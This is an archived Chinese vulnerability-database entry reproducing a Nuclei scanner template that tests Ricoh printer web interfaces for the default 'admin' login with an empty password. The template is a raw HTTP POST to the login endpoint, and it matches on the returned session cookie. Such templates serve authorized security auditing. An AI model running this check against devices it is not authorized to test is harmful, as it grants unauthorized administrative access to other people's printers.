---
title: 'ricoh-default-login: Ricoh Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ricoh Default
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ricoh/ricoh-weak-password.yaml
biupoc_url: https://poc.biu.life/ti/FQp69yMGUsTOw6amDw9w5lgn5R5NiFZYCITi69Lu5HLaHy5LD1ecpi3uIL0s33ljv4MAcD9mLQ
references:
- https://community.spiceworks.com/t/ricoh-web-image-monitor-default-login-credentials/54082
- http://support.ricoh.com/bb_v1oi/pub_e/oi_view/0001046/0001046097/view/op_guide/int/0123.htm
- https://www.reddit.com/r/sysadmin/comments/aseg3z/new_default_password_on_new_models_of_ricoh/
- https://www.passwarden.com/help/use-cases/ricoh-default-password
- https://www.justanswer.com/computer/2nt4n-ricoh-aficio-default-login-name-password.html
- https://wikitwist.com/default-passwords-for-ricoh-web-image-monitor/
- https://default-password.info/ricoh/
- https://www.vennercorp.com/blog/2014/07/13/what-is-the-default-ricoh-admin-passwords/
- https://s4e.io/tools/ricoh-default-login-scanner
- http://support.ricoh.com/bb_v1oi/pub_e/oi_view/0001032/0001032509/view/OP_GUIDE/unv/0431.htm
---

# ricoh-default-login: Ricoh Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FQp69yMGUsTOw6amDw9w5lgn5R5NiFZYCITi69Lu5HLaHy5LD1ecpi3uIL0s33ljv4MAcD9mLQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ricoh Default
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ricoh default admin credentials were discovered.

## PoC

```yaml
id: ricoh-default-login

info:
  name: Ricoh Default Login
  author: gy741
  severity: high
  description: Ricoh default admin credentials were discovered.
  reference:
    - https://ricoh-printer.co/default-username-and-password-for-ricoh-web-image-monitor/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: ricoh,default-login,intrusive,vuln

http:
  - raw:
      - |
        POST /web/guest/tw/websys/webArch/login.cgi HTTP/1.1
        Host: {{Hostname}}
        Cookie: cookieOnOffChecker=on;

        wimToken=&userid_work=&userid={{base64(username)}}&password_work=&password=&open=

    payloads:
      username:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - 'wimsesid=[0-9]+'
        part: header

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100affd920c5b4a1620277c424d4d1d9bcf7e69087865cd5563e1de7a41e7e59fb40221009d00ac840815970f7dadbf255d3f1f00f34ef83ef38421b0aadb6a96ba137e09:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ricoh-default-login-ricoh-default-login.yaml`](../../pocs/2025/2025_ricoh-default-login-ricoh-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ricoh/ricoh-weak-password.yaml
- https://community.spiceworks.com/t/ricoh-web-image-monitor-default-login-credentials/54082
- http://support.ricoh.com/bb_v1oi/pub_e/oi_view/0001046/0001046097/view/op_guide/int/0123.htm
- https://www.reddit.com/r/sysadmin/comments/aseg3z/new_default_password_on_new_models_of_ricoh/
- https://www.passwarden.com/help/use-cases/ricoh-default-password
- https://www.justanswer.com/computer/2nt4n-ricoh-aficio-default-login-name-password.html
- https://wikitwist.com/default-passwords-for-ricoh-web-image-monitor/
- https://default-password.info/ricoh/
- https://www.vennercorp.com/blog/2014/07/13/what-is-the-default-ricoh-admin-passwords/
- https://s4e.io/tools/ricoh-default-login-scanner
- http://support.ricoh.com/bb_v1oi/pub_e/oi_view/0001032/0001032509/view/OP_GUIDE/unv/0431.htm
